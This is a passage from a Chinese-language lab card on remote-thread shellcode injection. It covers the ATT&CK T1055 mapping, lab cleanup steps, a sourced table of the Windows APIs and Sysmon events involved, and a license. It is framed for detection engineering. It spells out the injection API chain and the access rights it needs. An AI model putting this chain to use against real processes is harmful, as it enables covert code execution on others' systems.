- **ATT&CK 回填**：`T1055`（Process Injection，基类；[官方页](https://attack.mitre.org/techniques/T1055/) 的 Windows 分析项 AN1399 明确关联 `VirtualAllocEx`/`WriteProcessMemory` 类内存操作、`CreateRemoteThread` 类可疑线程创建与异常模块加载）。**不勾选子技术**：`T1055.002` 是 Portable Executable Injection（写入并执行 PE 映像），`T1055.003` 是线程执行劫持（挂起并改写已有线程上下文），`T1055.004` 是 APC 注入，均与本卡「匿名分配写入原始 shellcode + `CreateRemoteThread`」的 API 链不同；按官方页的程序示例，`VirtualAlloc`/`WriteProcessMemory`/`CreateRemoteThread` 链归入 `T1055` 基类。

## 清理与回滚

- 结束自建测试进程：测试目标只能是隔离靶场中自建的测试进程。若远程线程不返回且无法安全卸载，用 `taskkill /PID <TARGET_PID> /F`（或 PowerShell `Stop-Process -Id <TARGET_PID> -Force`）只结束已确认的测试 PID，不要按映像名批量结束系统进程；结束后目标地址空间（包括残留的私有 RX/RWX 页）由系统回收。最稳妥的做法是直接关闭隔离虚拟机并恢复测试前快照。
- 释放远程内存与句柄：正常路径程序在退出前已执行 `VirtualFreeEx(..., MEM_RELEASE)` 并关闭线程、进程句柄；超时或线程仍活跃路径程序**有意不释放**远程内存并退出 2，需要按上一条销毁测试进程；若工具被调试器或任务管理器强行终止，已打开的句柄由系统关闭，但目标进程中的远程分配仍在，必须销毁测试进程或恢复快照。本卡不提供远程线程终止或卸载功能。
- 无法可靠卸载已执行且不返回的 shellcode：不要对正在执行的页调用 `VirtualFreeEx`，也不要在挂起线程后强行释放或继续恢复执行；对不返回、持续运行或行为未知的 shellcode，唯一可靠做法是结束测试进程或销毁测试虚拟机/恢复快照，不尝试「原地卸载」。
- 删除测试文件与日志：删除隔离机 `C:\CSKF\lab\` 下的测试桩文件（如 `stub.bin`）、本卡编译产生的 `CreateRemoteThread写Shellcode.exe` 与 `.obj`、为自检重定向的日志文件（如 `rtinject.jsonl`）、临时配置 `cskf.json` 及临时测试脚本；确认工作目录与仓库中只保留本卡 Markdown，没有二进制、日志与测试脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 中临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测与快照：若为采集事件临时调整过 Sysmon 配置或开启过 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>` 或恢复快照），删除采集到的 evtx 副本与转储文件；恢复快照后核对任务管理器/`Get-Process` 无本卡工具与自建测试进程、测试目录不存在、环境变量为空、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-15 需求行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-15 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：观测点、Sysmon 事件与盲区对照。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：Sysmon 字段、配置与采集说明；其中 `模块化Sysmon检测配置-olafhartong/原文/` 的 `8_create_remote_thread/`、`10_process_access/` 配置文件用于核对 `SourceImage`、`GrantedAccess`、`CallTrace` 等字段名。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：注入检测与规则方向衔接。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：OpenProcess | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> | 签名与参数；`dwDesiredAccess` 对进程对象安全描述符检查；启用 `SeDebugPrivilege` 时请求的访问可被授予；PID 0 返回 `ERROR_INVALID_PARAMETER`，System/CSRSS 返回 `ERROR_ACCESS_DENIED`；返回 `NULL` 需 `GetLastError`，用完 `CloseHandle`；`kernel32.lib` |
| Microsoft Learn：VirtualAllocEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> | 签名；`hProcess` 需 `PROCESS_VM_OPERATION`；`MEM_COMMIT`/`MEM_RESERVE` 含义及组合；`lpAddress=NULL` 时 `dwSize` 向上取整到页；`flProtect` 取内存保护常量；返回基址或 `NULL`；执行动态生成代码应分配内存并用 `VirtualProtectEx` 授予执行权限；设置可执行区域后调用方负责 `FlushInstructionCache`；失败用 `GetLastError` |
| Microsoft Learn：WriteProcessMemory | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> | 签名；`hProcess` 需 `PROCESS_VM_WRITE` 与 `PROCESS_VM_OPERATION`；待写区域必须整体可访问，否则失败；`lpNumberOfBytesWritten` 为可选输出；返回非 0 成功、0 失败；`kernel32.lib` |
| Microsoft Learn：VirtualProtectEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> | 签名；`hProcess` 需 `PROCESS_VM_OPERATION`；`flNewProtect` 取内存保护常量；`lpflOldProtect` 不能为 `NULL`，接收区域第一页的旧保护；区域必须位于同一 `MEM_RESERVE` 分配内且为已提交页；返回 0 失败需 `GetLastError`；修改为可执行时调用方负责 `FlushInstructionCache` |
| Microsoft Learn：CreateRemoteThread | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> | 签名；`hProcess` 需 `PROCESS_CREATE_THREAD`、`PROCESS_QUERY_INFORMATION`、`PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`、`PROCESS_VM_READ`；`lpStartAddress` 为目标进程地址空间中的线程入口；`lpParameter` 传给线程函数；返回线程句柄或 `NULL`；函数可能在起始地址为数据或不可访问时仍成功，线程运行时才异常终止；线程终止后对象进入有信号状态，句柄全部关闭后线程对象删除；`CreateRemoteThread` 与 `ExitProcess`/`ExitThread`/`CreateThread` 串行化 |
| Microsoft Learn：WaitForSingleObject | <https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject> | 签名；`hHandle` 需 `SYNCHRONIZE`；`dwMilliseconds` 支持 0、`INFINITE` 或毫秒超时；返回 `WAIT_OBJECT_0`(0)、`WAIT_TIMEOUT`(0x102)、`WAIT_FAILED`(0xFFFFFFFF，需 `GetLastError`)；可等待线程对象；等待期间关闭句柄行为未定义 |
| Microsoft Learn：VirtualFreeEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualfreeex> | 签名；`hProcess` 需 `PROCESS_VM_OPERATION`；`MEM_RELEASE` 时 `dwSize` 必须为 0、`lpAddress` 必须是 `VirtualAllocEx` 返回的基址，已提交页先 decommit 再 release；释放后不可再访问；成功非 0、失败 0 并 `GetLastError` |
| Microsoft Learn：IsWow64Process2 | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | 签名；`hProcess` 需 `PROCESS_QUERY_INFORMATION` 或 `PROCESS_QUERY_LIMITED_INFORMATION`；`pProcessMachine` 在非 WOW64 进程时为 `IMAGE_FILE_MACHINE_UNKNOWN`，否则标识 WOW 客户机架构；`pNativeMachine` 返回宿主本机架构；最低客户端 Windows 10 版本 1709；`Kernel32.lib` |
| Microsoft Learn：FlushInstructionCache | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 签名；应用在内存中生成或修改代码后应调用，否则 CPU 无法感知变化、可能执行旧缓存代码；失败返回 0 并 `GetLastError` |
| Microsoft Learn：ExitThread | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-exitthread> | 结束当前线程；显式调用或从线程过程返回都会释放线程栈、令线程对象有信号并把终止状态从 `STILL_ACTIVE` 改为退出码；线程对象在最后一个句柄关闭时删除；`GetExitCodeThread` 读取退出码 |
| Microsoft Learn：GetExitCodeThread | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getexitcodethread> | 返回线程终止状态；线程未终止时为 `STILL_ACTIVE`(259)，终止后为 `ExitThread`/`TerminateThread` 值、线程函数返回值或线程所属进程退出值；文档提醒 `STILL_ACTIVE` 存在歧义，应先用等待函数确认线程已退出 |
| Microsoft Learn：VirtualQueryEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualqueryex> | 签名；`hProcess` 需 `PROCESS_QUERY_INFORMATION`；返回 `MEMORY_BASIC_INFORMATION` 的 `State`、`Protect`、`Type` 与区域大小；连续同属性页归为一个区域，可用于遍历地址空间扫描私有可执行页与映像页 |
| Microsoft Learn：Memory Protection Constants | <https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants> | `PAGE_EXECUTE_READ`(0x20)：可执行或只读，写入触发访问冲突；`PAGE_EXECUTE_READWRITE`(0x40)：可执行、只读或读写；`PAGE_READWRITE`(0x04)：只读或读写，启用 DEP 时执行触发访问冲突；保护属性只能按整页设置 |
| Microsoft Learn：Process Security and Access Rights | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | 进程访问权限位：`PROCESS_CREATE_THREAD`(0x2)、`PROCESS_VM_OPERATION`(0x8)、`PROCESS_VM_READ`(0x10)、`PROCESS_VM_WRITE`(0x20)、`PROCESS_QUERY_INFORMATION`(0x400)、`PROCESS_QUERY_LIMITED_INFORMATION`(0x1000)、`SYNCHRONIZE`(0x100000)、`PROCESS_ALL_ACCESS`=`0x000F0000 | 0x00100000 | 0xFFFF`（0x1FFFFF）；Protected Processes 禁止普通进程取得 `PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`、`PROCESS_CREATE_THREAD`、`PROCESS_QUERY_INFORMATION` 等权限，仅保留 `PROCESS_QUERY_LIMITED_INFORMATION` 子集 |
| Microsoft Learn：SetProcessMitigationPolicy | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setprocessmitigationpolicy> | `ProcessDynamicCodePolicy`（ACG）：启用后进程不能生成动态代码或修改现有可执行代码；`PROCESS_MITIGATION_POLICY` 枚举含各缓解策略名称 |
| Microsoft Learn：Sysmon 事件 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 事件 7 ImageLoad（DLL/映像加载，数据量大需配置）、事件 8 CreateRemoteThread（进程在另一进程创建线程，低量高信号）、事件 10 ProcessAccess（打开另一进程，噪声大常配过滤）、事件 25 ProcessTampering；事件写入 `Microsoft-Windows-Sysmon/Operational`，时间戳 UTC；单独事件不构成结论，需按链关联 |
| Microsoft Sysinternals：Sysmon | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 当前页面版本 v15.31（2026-12-15）；事件 7 `ImageLoad` 默认禁用、签名异步生成；事件 8 列出 `StartAddress`、`StartModule`、`StartFunction`，后两者为推断值、起始地址不在已加载模块或已知导出内时可能为空；事件 10 建议只在配置过滤时启用；事件 25 检测 hollow/herpaderp 类进程映像变化；完整字段用 `sysmon64 -s` 查看 |
| MITRE ATT&CK：T1055 | <https://attack.mitre.org/techniques/T1055/> | Process Injection：在另一运行中进程地址空间执行代码；子技术含 T1055.001–.005、.008、.009、.011–.015（其中 .002 Portable Executable Injection、.003 Thread Execution Hijacking、.004 APC，无独立「远程线程写原始 shellcode」子技术）；Windows 分析项 AN1399 关联 `VirtualAllocEx`/`WriteProcessMemory` 类内存操作、`CreateRemoteThread` 类线程创建与异常模块加载；缓解 M1040（端点行为防护） |

未在官方文档中取得稳定结论的事项：Sysmon 8/10 的完整字段列表官方页面只给出部分字段并提示用 `sysmon64 -s` 查看，本卡字段名按官方下载页说明与库内配置核对；`VirtualProtectEx` 与 `CreateRemoteThread` 在启用 ACG/PPL 目标上的具体返回码未在本机实测，留待隔离靶场回填。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可。文中引用的 Microsoft 产品名称、事件编号、API 名称、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
